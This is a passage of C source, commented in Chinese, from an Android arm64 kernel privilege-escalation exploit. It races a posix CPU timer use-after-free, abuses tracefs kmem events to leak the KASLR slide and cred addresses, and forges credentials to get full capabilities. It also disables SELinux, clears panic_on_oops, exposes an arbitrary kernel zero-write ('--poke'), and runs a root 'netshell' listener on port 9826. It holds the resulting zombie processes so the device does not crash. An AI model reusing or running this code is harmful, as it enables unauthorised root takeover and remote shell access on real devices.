    if (g_poison > 0) {
        /* 托管模式：僵尸会 reparent 给 keeper（subreaper 且永不 wait），
         * 所以本进程可以真的退出——这正是托管模式存在的意义。 */
        if (g_keeper) {
            clog_line(C_YELLOW,
                      "[移交] %d 个竞态僵尸交给 keeper 看管（subreaper 不 wait，"
                      "树永远不会被遍历）。本进程正常退出，rc=%d，日志 %s",
                      g_poison, rc, g_keeper_log);
            log_sync();
            return rc;
        }
        if (rc == 0)
            clog_line(C_YELLOW,
                      "[常驻] 提权已完成，但必须把 %d 个竞态僵尸守到设备重启："
                      "它们退出时本该走的 release_task -> posix_cpu_timers_exit "
                      "-> rb_next 会踩悬垂树（ramoops 已证）。主进程停在原地，"
                      "netshell 与 --exec 不受影响；勿 kill -9、勿拔电。",
                      g_poison);
        else
            clog_line(C_RED,
                      "[致命] %d 个竞态僵尸的定时器树是悬垂的：本进程退出后它们"
                      "会过继给 init，init 收尸时必然踩野指针（ramoops 已证）。"
                      "程序停在原地，Ctrl+C 已屏蔽。要恢复请重启设备。",
                      g_poison);
        log_sync();
        for (;;) pause();
    }
    return rc;
}

/* keeper 的全部工作：不 wait、不退出、不碰任何东西。
 * pause() 会被 SIGCHLD 打断，回到循环继续停 —— 僵尸原样留着。 */
static void keeper_loop(void)
{
    for (;;) pause();
}

/* worker 干净收尾（一个僵尸都没留）时通知 keeper 收工，避免白白多挂一个
 * 必须重启才能清掉的进程。有这个信号的只有"没走到 UAF 就失败"的路径；
 * 只要动过竞态，worker 就不会发它。 */
static void keeper_quit(int sig)
{
    (void)sig;
    _exit(0);
}

/* 建立 launcher -> keeper -> worker 三层结构。
 * 返回 1：本进程是 worker，继续跑；
 * 返回 -1：未启用托管（fork/prctl 失败），调用方按普通模式继续；
 * 不返回 0：launcher 已 _exit，keeper 落在 keeper_loop() 里。 */
static int spawn_keeper(void)
{
    pid_t k, w;
    int fd;

    /* fork 之前把已有输出吐干净：否则缓冲会被两份进程各写一次，
     * 日志里出现重复的 [profile] 行 */
    fflush(NULL);

    k = fork();
    if (k < 0) return -1;
    if (k > 0) {
        /* launcher：把终端还给调用方。这行会出现在提示符之前。 */
        fprintf(stderr, "[keeper] 已转入后台，日志：%s\n"
                        "         跟随查看：tail -f %s\n",
                g_keeper_log, g_keeper_log);
        fflush(stderr);
        _exit(0);
    }

    (void)setsid();
    set_proc_name("keeper");
    if (prctl(PR_SET_CHILD_SUBREAPER, 1, 0, 0, 0) < 0)
        return -1;                    /* 没有 subreaper 就没有托管，退回普通模式 */
    /* 铁律 1：SIGCHLD 必须是 SIG_DFL。设成 SIG_IGN 会让内核直接 reap 子进程。 */
    signal(SIGCHLD, SIG_DFL);
    /* keeper 越难死越好：它死了，僵尸就归 init 了。SIGKILL 拦不住，认了。 */
    signal(SIGHUP,  SIG_IGN);
    signal(SIGINT,  SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGUSR1, keeper_quit);     /* worker 确认没留僵尸时的收工信 */

    w = fork();
    if (w < 0) return -1;
    if (w == 0) {
        /* worker：终端已经还回去了，日志只能落文件 */
        set_proc_name("worker");
        fd = open(g_keeper_log, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd >= 0) { dup2(fd, STDOUT_FILENO); dup2(fd, STDERR_FILENO);
                       if (fd > STDERR_FILENO) close(fd); }
        fd = open("/dev/null", O_RDONLY);
        if (fd >= 0) { dup2(fd, STDIN_FILENO); if (fd > STDIN_FILENO) close(fd); }
        setvbuf(stdout, NULL, _IOLBF, 0);
        g_keeper = 1;
        return 1;
    }
    keeper_loop();
    return 0;                         /* 不可达 */
}

/* STAGE_LOG：按正文里的中文关键词自动分级着色（统一三色）。
 * 失败→红，成功→绿，其余（正常运行 / 警告 / 进度）→黄。 */
static const char *stage_color(const char *fmt)
{
    if (strstr(fmt, "失败") || strstr(fmt, "错误") || strstr(fmt, "异常") ||
        strstr(fmt, "无法") || strstr(fmt, "放不下") || strstr(fmt, "重叠") ||
        strstr(fmt, "不合理") || strstr(fmt, "不是 SIGKILL") ||
        strstr(fmt, "发送守护指令失败")) return C_RED;
    if (strstr(fmt, "已确认") || strstr(fmt, "命中") || strstr(fmt, "完成") ||
        strstr(fmt, "已植入") || strstr(fmt, "已监听")) return C_GREEN;
    /* 只给「步骤标题行」上青：fmt 以 E1/E2/E3… 加空格开头，例如
     * "E3 第 1/4 轮：获取CAP"、"E1 第 1/6 轮：泄漏 cred 地址"。
     * 步骤内部的具体过程行仍按黄/红/绿走，避免整段变色反而看不清。 */
    if (fmt[0] == 'E' && fmt[1] >= '0' && fmt[1] <= '9' && fmt[2] == ' ')
        return C_CYAN;
    return C_YELLOW;
}

#define FULLCAP UINT64_C(0x1ffffffffff)

/*
 * 落袋 cap 掩码：默认就是 FULLCAP（0x1ffffffffff，Linux 6.1 全部 41 位
 * bit0..40）。--low-cap 可降回低 32 位全 1，作为兼容选项。
 *
 * 关键一：perm/eff/bset 三格必须写同一个值，尤其 bset 不能漏。
 *   6.1 security/commoncap.c 的 handle_privileged_root()：
 *       if (__is_eff(root_uid,new) || __is_real(root_uid,new))
 *           new->cap_permitted = cap_combine(old->cap_bset, old->cap_inheritable);
 *       if (__is_eff(root_uid,new)) *effective = true;
 *   cap_bprm_creds_from_file() 随后 new->cap_effective = new->cap_permitted。
 *   也就是说 exec 时 ksud 的 cap 是从 cap_bset 重建的 —— 只写 perm/eff
 *   不同步 bset，exec 之后照样丢 cap。FULLCAP 的 bit32..40 尤其靠这一格。
 *
 * 关键二：身份校正不能省。settle 之后要把 uid/gid 校正为 0，
 *   cap_task_fix_setuid -> cap_emulate_setxuid()：「非 root → root 时
 *   effective = permitted」，而 setresuid 本身要 CAP_SETUID 准入。
 *   FULLCAP 里包含 SETUID/SETGID，所以这一步天然满足。
 */
#define CAP_SYS_MODULE_BIT UINT64_C(0x10000)
#define CAP_SYS_MODULE_NUM 16          /* 位号，prctl(PR_CAPBSET_READ) 要这个 */

/* 实际落袋的 cap 掩码，默认 FULLCAP（全部 41 位）。
 * --full-cap = FULLCAP=0x1ffffffffff（默认行为，显式给出是幂等的）
 * --low-cap  = 0xffffffff           （兼容选项，低 32 位全写）
 * pattern 写入 / settle 的 capset 都引用它，保证两处一致。 */
#define LOWCAP UINT64_C(0xffffffff)
static uint64_t g_cap_mask = FULLCAP;

/*
 * Gap between the k_itimer rb_node and the forged cred.
 *
 * The rb_node sits exactly at victim+kitimer_node. On 5.15/6.1
 * cred->usage(4B)+uid(4B) overlay __rb_parent_color, so "usage != 0 && uid == 0"
 * always produces a __rb_parent_color with zero high half; rb_parent() then
 * returns a user-range pointer and the race child's exit walks it in
 * posix_cpu_timers_exit -> timerqueue_del -> rb_next (level-1 translation
 * fault, panic). Placing the cred CRED_SHIFT bytes away lets the rb_node stay a
 * zeroed leaf (parent == NULL) while the cred keeps usage != 0 and uid == 0.
 */
#define CRED_SHIFT 0x40u
#define TASK_VENDOR_EXTRA_MAX 0x400U   /* 厂商对 task_struct 的追加量上限 */

/* 编译期表 vs 运行时内核：只比 major.minor。
 *
 * 同一 KMI 的补丁号差异不影响偏移；跨 KMI 则必然错——把别的内核的 .data
 * 地址写到这台机器上，比写失败危险得多。早一步说清楚，比事后看 ramoops 便宜。 */
static void release_mm(const char *release, char *out, size_t n)
{
    size_t i = 0;
    while (release[i] && release[i] != '.') i++;          /* major */
    if (release[i] == '.') {
        i++;
        while (release[i] && release[i] != '.' && release[i] != '-') i++;
    }
    if (i >= n) i = n - 1;
    memcpy(out, release, i);
    out[i] = 0;
}

static int profile_check_release(void)
{
    struct utsname u;
    char want[16], got[16];
    const char *expected = P.release[0] ? P.release : TARGET_RELEASE;
    if (uname(&u)) return 0;
    release_mm(expected, want, sizeof(want));
    release_mm(u.release, got, sizeof(got));
    if (strcmp(want, got)) {
        LOG_ERR("内核 %s 与%s %s 的 major.minor 不一致，偏移不适用",
                u.release, g_profile_loaded ? "运行时画像" : "编译表", expected);
        LOG_ERR("请按这台机器的内核重编：make devices=%s，或选择匹配的 boot.img 重新解析",
                u.release);
        LOG_ERR("若确认表是对的（厂商改过 release 串），加 --force-release");
        return -1;
    }
    if (g_profile_loaded) {
        if (strcmp(u.release, expected)) {
            LOG_ERR("运行时画像 release=%s 与当前内核 %s 不一致，拒绝使用",
                    expected, u.release);
            return -1;
        }
        LOG_INFO("[profile] 运行时画像 release=%s 与当前内核一致", expected);
        return 0;
    }
    if (strcmp(u.release, TARGET_RELEASE))
        LOG_V1("[profile] 内核 %s 与编译表 %s 同 KMI，补丁号不同（通常可用）",
               u.release, TARGET_RELEASE);
    return 0;
}

/* ==========================================================================
 * 全局状态
 * ========================================================================== */
static uint64_t g_slide;         /* KASLR slide，随每次启动变化 */
static int g_slide_known;        /* slide 是否可信（stage_a 命中或 --slide 给定） */
static uint64_t g_task;          /* current 的 task_struct 内核虚拟地址 */
static int g_panic_defused;      /* panic_on_oops 是否已清零（写原语或 sysctl） */
/* panic 之后的自动重启延迟（/proc/sys/kernel/panic）：固定 10 秒。
 * 0 表示 panic 后停住、只能长按电源；10 表示等 10 秒自动 reboot。
 * 注意写原语清 panic_on_oops 那一槽（8 字节）会连带清掉 +4 的 panic_timeout，
 * 所以「关 oops panic」和「设自动重启」必须成对做，否则留下的是 0 = 不重启。 */
static int g_panic_timeout = 10;
static int g_panic_timeout_ok;   /* 已回读确认为 g_panic_timeout */
static uint64_t g_cred_kva;      /* 回填页里伪造 cred 的内核线性地址 */
static int      g_plant_cred;    /* 回填形态：0=平铺 rb_node 写 0，1=伪造整页 cred */
/* 提权只发生在 cred_child；主进程仍是 uid=2000(shell)。netshell 必须
 * 由 uid=0 的 rootd 反拉执行，否则 "nc 连上不是 root"。
 * 这里记录自身绝对路径，供 rootd 经 sh -c 重新拉起本程序的内部监听模式。 */
static char     g_self_path[512] = "/data/local/tmp/exp";
static int      g_kmem_filter_ok; /* kmem_cache_alloc 的 pid filter 是否生效 */
static int      g_selinux_only;  /* 仅关闭 SELinux，不提权、不启动 netshell */
/* SELinux 没关成功时是否还要硬跑 E3。默认 0 = 拦下来。
 *
 * 拦的理由：enforcing 下 selinux_capget/selinux_capset 会拒掉
 * cred_child 的 capget（errno=13），E3 的四轮 plant
 * 全都白烧 —— 每轮留一个悬垂僵尸，8 个僵尸之后 finish() 因为
 * g_poison>0 直接永久 pause，这台设备当场变成「必须重启才能再跑」。
 * 而且四轮 plant 都会改 task->cred，改完却验证不了，是最坏的状态。
 * 所以宁可停在「残血 DAC root」这一步，也不进 E3。 */
static int      g_force_e3;

/* ---- 提权后自动拉起的 KernelSU 系特权管理器（ksud）----
 * 支持的管理器包名；APK 的 lib 目录里 >5MB 的 .so 就是 ksud 本体
 * （libksud.so 等）。定位在提权前（pm path + stat，不需要 root），复制到
 * /data/adb/ksud（0755）并以 shell 域执行 late-load 交给 cred_child(uid=0)。
 * 装了多个时用 --set-kernelsu <包名> 指定用哪个；未指定按下面顺序取第一个。 */
static const char *const g_ksu_pkgs[] = {
    "com.sukisu.nova",
    "com.sevenk.core",
    "me.weishu.kernelsu",
    "com.xecpro.kernel",
};
#define KSU_PKG_N ((int)(sizeof(g_ksu_pkgs) / sizeof(g_ksu_pkgs[0])))
static char g_set_kernelsu[128];  /* --set-kernelsu <pkg>：空 = 自动定位 */
static char g_ksud_src[768];      /* 定位到的 >5MB so 绝对路径 */
static char g_ksud_pkg[128];      /* 选定的管理器包名（同时传给 --package-name） */
static int  g_ksud_found;

/* 编译表与 uname 的 major.minor 不一致时默认拒绝执行：写错 .data 地址比写失败
 * 危险得多。--force-release 是给「内核 release 串被厂商改过、但表其实对得上」
 * 这种情况留的逃生口。 */
static int      g_force_release;
/* ---- KASLR slide 窗口：按 arm64 新版公式推导 ----------------------------
 *
 * 上游 arch/arm64/kernel/pi/kaslr_early.c：
 *
 *     mask   = ((1UL << (VA_BITS_MIN - 2)) - 1) & ~(SZ_2M - 1);
 *     offset = BIT(VA_BITS_MIN - 3) + (seed & mask);
 *
 * VA_BITS_MIN 取 target.h 的 TARGET_VA_BITS（本机 39，编译期固定，不开放
 * 命令行开关）。39 位时：
 *     mask   = ((1<<37)-1) & ~0x1FFFFF = 0x1FFFE00000（128 GiB - 2 MiB）
 *     offset ∈ [BIT(36), BIT(36)+mask] = [0x1000000000, 0x2FFFE00000]
 *              = [64 GiB, 192 GiB)，步进 2 MiB
 *
 * 也就是说 slide 不是「从 _text 链接地址到 VA 顶随便取」，而是被钉在
 * 64~192 GiB 这条 128 GiB 宽的带上。窗口外的高票值通常来自 vmemmap
 * （0xfffffffdxxxxxxxx），不是 do_timer_create 的 call_site —— 写原语
 * 拿它算目标地址会直接踩坏内核，所以这道闸门在 stage_a 与写原语前都要过。
 */
#define GK_SZ_2M           (UINT64_C(1) << 21)
#define GK_SLIDE_MIN       (UINT64_C(1) << (TARGET_VA_BITS - 3))
#define GK_SLIDE_MASK      (((UINT64_C(1) << (TARGET_VA_BITS - 2)) - 1) \
                            & ~(GK_SZ_2M - 1))
#define GK_SLIDE_MAX       (GK_SLIDE_MIN + GK_SLIDE_MASK)

/* --slide 显式给了窗口外的值时置 1：此时只校验 2 MiB 对齐，不再卡窗口，
 * 免得用户明确指定的 slide 被自己的闸门拒掉。 */
static int g_slide_user;

static int slide_in_window(uint64_t d)
{
    if (d & (GK_SZ_2M - 1)) return 0;
    if (g_slide_user) return 1;
    return d >= GK_SLIDE_MIN && d <= GK_SLIDE_MAX;
}
static int      g_kaslr_only;    /* 仅泄露 KASLR slide：校准 A 完成即退出 */
static int      g_lmap_only;     /* 仅泄露 page_offset：校准 B 完成即退出 */

/* ---- 写零直通车：--poke ------------------------------------------------
 * 不经提权链，只把 8 字节 0 写到指定内核地址。is_link=1 表示参数是画像
 * 里的链接地址，运行时加 g_slide；否则按绝对值直接用（/proc/kallsyms 抄
 * 下来的就是绝对值）。每次 poke 消耗一次 UAF，并留下一个 --exec-hold
 * 守墓进程——这是必要的，树已经脏了，收尸就 oops。 */
#define MAX_POKES 32
/* 目标类型：命令行给的运行时绝对地址 / 链接地址（+g_slide）。 */
enum poke_kind {
    POKE_ABS,           /* 命令行给的运行时绝对地址 */
    POKE_LINK,          /* 命令行给的链接地址，+g_slide */
};
struct poke_ent { uint64_t addr; int kind; const char *why; };
static struct poke_ent g_pokes[MAX_POKES];
static int      g_npoke;
static int      g_poke_retry = 3;   /* 每个地址最多试几次 */
static int      g_cred_only;     /* 仅探测一次 cred 分配地址：取到即退出 */
static int      g_timer_pin_failed; /* timer_probe 里 pin_cpu(0) 是否失败 */
/* g_poison（未回收僵尸计数）定义在 finish() 之前，见文件前部。 */
/* 实际生效的 per-cpu ring buffer 大小（KB）。disarm_all() 会把它压到 7，
 * 之后写 16384 在部分 ROM 上不生效，2048 条记录就只剩最后几十条。 */
static int      g_buffer_kb;
static int      g_netshell_port = 9826;

static uint64_t slide_addr(uint64_t link) { return link + g_slide; }

/* --- 阶段状态：无外部解析方，emit_status 现为 no-op（不输出） ---
 * 没有外部解析方消费这些 marker，原样输出只会刷屏，因此不再打印。
 * 保留函数签名与 fflush，所有调用点保持不变、无副作用。 */
static void emit_status(const char *stage, const char *status)
{
    (void)stage;
    (void)status;
    /* 不再输出 C98260_STATUS 状态行 */
    fflush(stdout);
}
#define STAGE_LOG(fmt, ...) do { \
    clog_line(stage_color(fmt), "[%s] " fmt, __func__, ##__VA_ARGS__); \
} while (0)
/* 成功级阶段日志：强制绿色 + 保留 [%s] 函数名前缀（不走 stage_color 自动判色）。
 * 用于明确「已达成」的里程碑行，语义上比 STAGE_LOG 的自动上色更强。 */
#define STAGE_LOG_OK(fmt, ...) do { \
    clog_line(C_GREEN, "[%s] " fmt, __func__, ##__VA_ARGS__); \
} while (0)
/* 诊断级阶段日志：文本/颜色/函数名前缀与 STAGE_LOG 完全一致，仅 g_verbose>=1
 * 时才显示。用于 cred / plant / 回执等默认无需看到的细节。 */
#define STAGE_LOG_V1(fmt, ...) do { \
    if (g_verbose >= 1) \
        clog_line(stage_color(fmt), "[%s] " fmt, __func__, ##__VA_ARGS__); \
} while (0)

/* ==========================================================================
 * 通用工具：tracefs 读写 / CPU 绑定 / 日志落盘
 * ========================================================================== */
/* 三个 .data 开关（panic_on_oops / kptr_restrict / sysctl_perf_event_paranoid）
 * 的地址来自 devices/<release>/target.h 的 TARGET_PANIC_LINK / TARGET_KPTR_LINK /
 * TARGET_PARANOID_LINK。画像里没有（值为 0）就不写——把别的内核的 .data 地址
 * 写到这台机器上，比不写危险得多。
 *
 * 两个写原语的共同前提是 8 字节对齐槽（写原语只能 8 字节 store）：
 *   - panic_on_oops 后面紧挨 int panic_timeout（+4，原值 -1），会被连带清 0；
 *     0 和 -1 都表示 panic 后不重启，对现场保留反而更有利。
 *   - sysctl_perf_event_paranoid 本身不是 8 字节对齐，前一个 4 字节是
 *     sysctl_unprivileged_bpf_disabled，两者拼成同一槽；写零同时清 paranoid
 *     与解禁非特权 BPF，都是「放宽」方向，无功能破坏。 */

#define TRACE   "/sys/kernel/tracing"
#define TRIGGER TRACE "/events/kmem/rss_stat/trigger"

static void log_sync(void) { (void)fdatasync(STDOUT_FILENO); }

static int write_file_mode(const char *path, const char *text, int extra)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC | extra);
    ssize_t n;
    size_t len = strlen(text);
    if (fd < 0) {
        int e = errno;
        LOG_V1("[tracefs] 打开失败 %s errno=%d (%s)", path, e, strerror(e));
        /* trigger_cmd() 依赖 errno==EEXIST 判定重复注册；strerror 可能改
         * errno，显式恢复，保证 -v 不改变任何控制流。 */
        errno = e;
        return -1;
    }
    n = write(fd, text, len);
    int e = errno;
    close(fd);
    if (n != (ssize_t)len) {
        LOG_V1("[tracefs] 写入失败 %s n=%zd/%zu errno=%d (%s)",
               path, n, len, e, strerror(e));
        errno = e;
        return -1;
    }
    LOG_V3("[tracefs] 写成功 %s (%zu 字节)", path, len);
    return 0;
}
static int write_file(const char *path, const char *text)
{ return write_file_mode(path, text, 0); }

/* 设 buffer 并回读真实值。tracefs 的 buffer_size_kb 写入不保证生效
 * （部分 ROM 上限被裁到 7 KB/核），而 trace_pipe_raw 是全消费读，
 * buffer 一旦只有 7 KB，2048 条 k_itimer 记录只剩最后 ~120 条，
 * 众数照样能算 —— 前提是窗口内不要再灌噪声记录。 */
static int set_buffer_kb(int kb)
{
    char want[32], buf[32] = {0};
    int fd;
    ssize_t r;

    snprintf(want, sizeof(want), "%d\n", kb);
    write_file(TRACE "/buffer_size_kb", want);
    fd = open(TRACE "/buffer_size_kb", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        r = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (r > 0) {
            buf[r] = 0;
            g_buffer_kb = atoi(buf);
        }
    }
    if (g_buffer_kb <= 0) {
        LOG_WARN("[buffer] 读不到 buffer_size_kb，按 7 KB/核 估算");
        g_buffer_kb = 7;
    } else if (g_buffer_kb < kb / 2) {
        LOG_WARN("[buffer] 请求 %d KB/核，实际只有 %d KB/核（约 %d 条 48B 记录），"
                 "本轮窗口会按这个容量裁剪 timer 数量", kb, g_buffer_kb,
                 g_buffer_kb * 1024 / 48);
    } else {
        LOG_V1("[buffer] %d KB/核（约 %d 条 48B 记录容量）",
               g_buffer_kb, g_buffer_kb * 1024 / 48);
    }
    return g_buffer_kb;
}

/* -v 环境自检：纯只读，不改 trace 状态。一眼看出哪个 tracefs 节点不可写，
 * 直接解释「直接写被拒 errno=..」以及校准 B 无样本的断点。 */
static void verbose_env_probe(void)
{
    static const char *nodes[] = {
        TRACE, TRACE "/tracing_on", TRACE "/trace", TRACE "/buffer_size_kb",
        TRACE "/events/kmem/kmem_cache_alloc/enable",
        TRACE "/events/kmem/mm_page_alloc/enable",
        TRACE "/events/kmem/rss_stat/enable",
        TRACE "/events/kmem/rss_stat/trigger",
        TRACE "/per_cpu/cpu0/trace",
        TRACE "/per_cpu/cpu0/trace_pipe_raw",
        "/sys/fs/selinux/enforce",
    };
    struct utsname u;
    if (g_verbose < 1) return;
    if (uname(&u) == 0)
        LOG_V1("[env] kernel=%s arch=%s pid=%d uid=%u euid=%u",
               u.release, u.machine, (int)getpid(), getuid(), geteuid());
    for (size_t i = 0; i < sizeof(nodes) / sizeof(nodes[0]); i++) {
        int r = access(nodes[i], R_OK) == 0;
        int w = access(nodes[i], W_OK) == 0;
        LOG_V1("[env] %-62s R=%s W=%s", nodes[i], r ? "Y" : "N", w ? "Y" : "N");
    }
}

static int trigger_cmd(const char *text)
{
    LOG_V2("[trigger] %s", text);
    if (!write_file(TRIGGER, text)) return 0;
    return errno == EEXIST ? 0 : -1;
}

/* 只 touch 一页触发一次 rss_stat 事件。rss_stat 的 enable 由调用方在
 * 整个采集窗口内保持为 1——kick 之后立刻把 RSS 抬起来就是这个语义。
 * 早期版本在这里写完 "1" 又立刻写 "0"，会把窗口内的 rss_stat 关掉，
 * 使挂在 rss_stat/trigger 上的 enable_event:... 命令永远不被触发。 */
static int kick_rss(void)
{
    unsigned char *page = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                               MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (page != MAP_FAILED) {
        ((volatile unsigned char *)page)[0] = 1;
        munmap(page, 4096);
    }
    return 0;
}

/* 批量制造 rss_stat 事件，跨过 TASK_RSS_EVENTS_THRESH。
 *
 * 这是 raw=0 的真正根因，不是 kick 时序问题。
 *
 * 内核的 rss_stat tracepoint 挂在 mm 的 RSS 计数器上，只有该任务的
 * RSS 变化量累积跨过 TASK_RSS_EVENTS_THRESH（64 页）时才会真正触发。
 * kick_rss() 只 touch 1 页 —— 计数器刚被 flush 时这一页根本跨不过阈值，
 * rss_stat 事件不发生，挂在它上面的 enable_event:kmem:kmem_cache_alloc
 * 就永远不会执行，kmem_cache_alloc 一直停在 soft-disabled（enable 回读
 * "1*"），于是一条记录都没有。
 *
 * 每轮 mmap 1 MiB、逐页写入 256 页（>> 64），munmap 时再产生一轮减少，
 * 保证每个 round 都至少跨一次阈值。 */
static void stir_rss(int rounds)
{
    const size_t pages = 256;
    const size_t len = pages * 4096u;
    for (int r = 0; r < rounds; r++) {
        unsigned char *m = mmap(NULL, len, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (m == MAP_FAILED) break;
        for (size_t p = 0; p < pages; p++)
            m[p * 4096u] = (unsigned char)(r + (int)p);
        munmap(m, len);
    }
}

/* 通用 kmem 事件启用。
 *   1) 优先直接写 events/kmem/<name>/enable；
 *   2) 部分 ROM 会拒绝直接写，则把 "enable_event:kmem:<name>" 挂到
 *      rss_stat/trigger 上，临时打开 rss_stat 并 kick 一次让命令生效；
 *   3) 仍失败则返回 -1，由调用方中止（绝不静默继续）。
 * 校准 B 早期版本对 mm_page_alloc 只做了裸 write_file 且不检查返回值，
 * 事件没启用时 text trace 里一行都没有，order1_pfns 必然为 0。 */
/* -v：回读目标事件的 enable 值。trigger 回退只是「注册规则」，真正启用
 * 要等 rss_stat 命中；此处回读到 0 正是校准 B 无样本的关键证据。 */
static void verbose_event_state(const char *name)
{
    char path[192], buf[16] = {0};
    ssize_t r;
    int fd;
    if (g_verbose < 1) return;
    snprintf(path, sizeof(path), TRACE "/events/kmem/%s/enable", name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        int e = errno;
        LOG_V1("[arm] 回读 %s 失败 errno=%d (%s)", name, e, strerror(e));
        return;
    }
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    buf[r > 0 ? (size_t)r : 0] = 0;
    LOG_V1("[arm] %s/enable 回读=%s", name, r > 0 ? buf : "(空)");
    if (r > 0 && strchr(buf, '*'))
        LOG_V2("[arm] %s 是 soft 模式（%s）：由 trigger 借道启用。"
               "本 ROM 上该状态仍会记录；若整轮无样本再考虑这条", name, buf);
}

/* 精确回读事件状态：
 *  -1 = 读不到（open/read 失败。真机上确实存在：SELinux 拒读 enable 文件，
 *       事件明明在记录，回读却一律失败。绝不能把这种情况当成「关闭」）
 *   0 = 明确读到 "0"，关闭
 *   1 = hard-enabled
 *   2 = "1*"，由 trigger 借道启用
 *
 * 关键：0 和 -1 必须分开。以前 open 失败直接 return 0，结果这台机器上
 * 每个事件回读都是 0，日志写成「三路都没能硬启用」，而下一行 collect_nth
 * 照样抓到 2048 条记录 —— 一次也没过就是这么被自己的回读判死的。 */
static int event_state(const char *name)
{
    char path[192], buf[16] = {0};
    ssize_t r;
    int fd, e;

    snprintf(path, sizeof(path), TRACE "/events/kmem/%s/enable", name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        e = errno;
        LOG_V1("[arm] 回读 %s enable 失败 errno=%d (%s)：按「未知」处理，不当作关闭",
               name, e, strerror(e));
        return -1;
    }
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0) return -1;
    buf[r] = 0;
    if (buf[0] != '1') return 0;
    return strchr(buf, '*') ? 2 : 1;
}

/* 触到「确实在记录」为止。必须用 stir_rss 而不是 kick_rss：单页 touch
 * 跨不过 TASK_RSS_EVENTS_THRESH(64 页)，trigger 根本不会执行。
 * 回读不可用（-1）时不再空转：读不到不等于没启用，交给调用方用 trace
 * 探针按事实判定。 */
static int wait_event_enabled(const char *name, int tries)
{
    for (int i = 0; i < tries; i++) {
        int st = event_state(name);
        if (st == 1) {
            if (i) LOG_V1("[arm] %s 在第 %d 轮 stir 后 hard-enabled", name, i);
            return 0;
        }
        if (st < 0) { stir_rss(1); return 0; }
        stir_rss(2);
        struct timespec nap = { .tv_nsec = 20000000L };
        nanosleep(&nap, NULL);
    }
    return event_state(name) == 1 ? 0 : -1;
}
static int arm_kmem_event(const char *name)
{    char path[192], cmd[128];
    snprintf(path, sizeof(path), TRACE "/events/kmem/%s/enable", name);
    if (!write_file(path, "1\n")) {
        int st = event_state(name);
        /* st < 0：回读不可用，但写已经成功——先按已启用处理，真相由
         * 回填的 trace 探针来判（读不到不等于没启用）。 */
        if (st == 1 || st < 0) {
            STAGE_LOG("已直接启用 %s%s", name, st < 0 ? "（回读不可用）" : "");
            verbose_event_state(name);
            return 0;
        }
        /* 写被接受但回读仍是 "1*"：事件登记上了却没真正记录，继续走 trigger */
        LOG_V1("[arm] 直接写 %s 被接受但回读=%s，仍走 trigger 路径", name,
               st == 2 ? "1*（soft-disabled）" : "0");
    }
    {
        int e = errno;
        LOG_V1("[arm] 直接写 %s 被拒 errno=%d (%s)；改走 rss_stat trigger 借道",
               path, e, strerror(e));
    }
    snprintf(cmd, sizeof(cmd), "enable_event:kmem:%s\n", name);
    if (!trigger_cmd(cmd)) {
        int st;
        LOG_V1("[arm] 已在 " TRIGGER " 注册规则：%s", cmd);
        write_file(TRACE "/events/kmem/rss_stat/enable", "1\n");
        /* 跨过 64 页阈值，让 enable_event 真正执行一次。
         * 只要不是「明确读到 0」就收手：2 是 trigger 借道（本 ROM 一直在
         * 记录），-1 是回读不可用（同上，事件其实在跳）。硬等 "1" 会让
         * 每轮多烧 24×(2MiB 缺页)，也是 ms=2500 那一截的来源。 */
        for (int t = 0; t < 24; t++) {
            stir_rss(2);
            st = event_state(name);
            if (st != 0) break;
            struct timespec nap = { .tv_nsec = 20000000L };
            nanosleep(&nap, NULL);
        }
        st = event_state(name);
        LOG_V1("[arm] trigger 落定：%s enable=%s rss_stat=%s",
               name, st < 0 ? "?(不可读)" : (st == 1 ? "1" : (st == 2 ? "1*" : "0")),
               event_state("rss_stat") == 1 ? "1"
                        : (event_state("rss_stat") < 0 ? "?(不可读)" : "0"));
        if (st == 0) {
            /* 第三招：set_event 总开关。有些 ROM 把 events/<sys>/<ev>/enable
             * 收得只剩 "1*"（soft，只有回调那一瞬在记录），却仍然允许
             * 往 set_event 写一行把事件硬启用——那条写走的是另一套接口。 */
            char line[96];
            snprintf(line, sizeof(line), "kmem:%s\n", name);
            if (!write_file(TRACE "/set_event", line)) {
                for (int t = 0; t < 8 && st == 0; t++) {
                    struct timespec nap = { .tv_nsec = 20000000L };
                    stir_rss(2);
                    nanosleep(&nap, NULL);
                    st = event_state(name);
                }
                if (st != 0) {
                    STAGE_LOG("改用 set_event 总开关启用 %s", name);
                    return 0;
                }
            } else {
                int e = errno;
                LOG_V1("[arm] set_event 写 %s 失败 errno=%d (%s)", name, e,
                       strerror(e));
            }
            LOG_WARN("[arm] %s 明确回读为 0：直接写、rss_stat trigger、"
                     "set_event 三条路都没启用 —— 窗口内大概率零记录", name);
            /* 交给调用方处理：继续跑下去只会拿到空 raw，还会在下一层
             * 再报一次「回读仍未启用」，把真正的原因埋掉。 */
            return -1;
        }
        STAGE_LOG_V1("直接写被拒，改用 trigger 回退启用 %s", name);
        return 0;
    }
    LOG_ERR("无法启用 %s（tracefs 不可写或事件不存在）", name);
    return -1;
}
static int arm_kmem_cache_alloc(void) { return arm_kmem_event("kmem_cache_alloc"); }
static void disarm_kmem_cache_alloc(void)
{
    write_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "0\n");
    trigger_cmd("disable_event:kmem:kmem_cache_alloc\n");
    kick_rss();
    trigger_cmd("!disable_event:kmem:kmem_cache_alloc\n");
    trigger_cmd("!enable_event:kmem:kmem_cache_alloc\n");
}
static int trace_off_on(void)
{
    if (write_file(TRACE "/tracing_on", "0\n") ||
        write_file_mode(TRACE "/trace", "", O_TRUNC)) return -1;
    return write_file(TRACE "/tracing_on", "1\n");
}
static void quiet_reclaim_trace(void)
{
    write_file(TRACE "/tracing_on", "0\n");
    trigger_cmd("!enable_event:kmem:mm_page_free\n");
    trigger_cmd("!enable_event:kmem:mm_page_alloc\n");
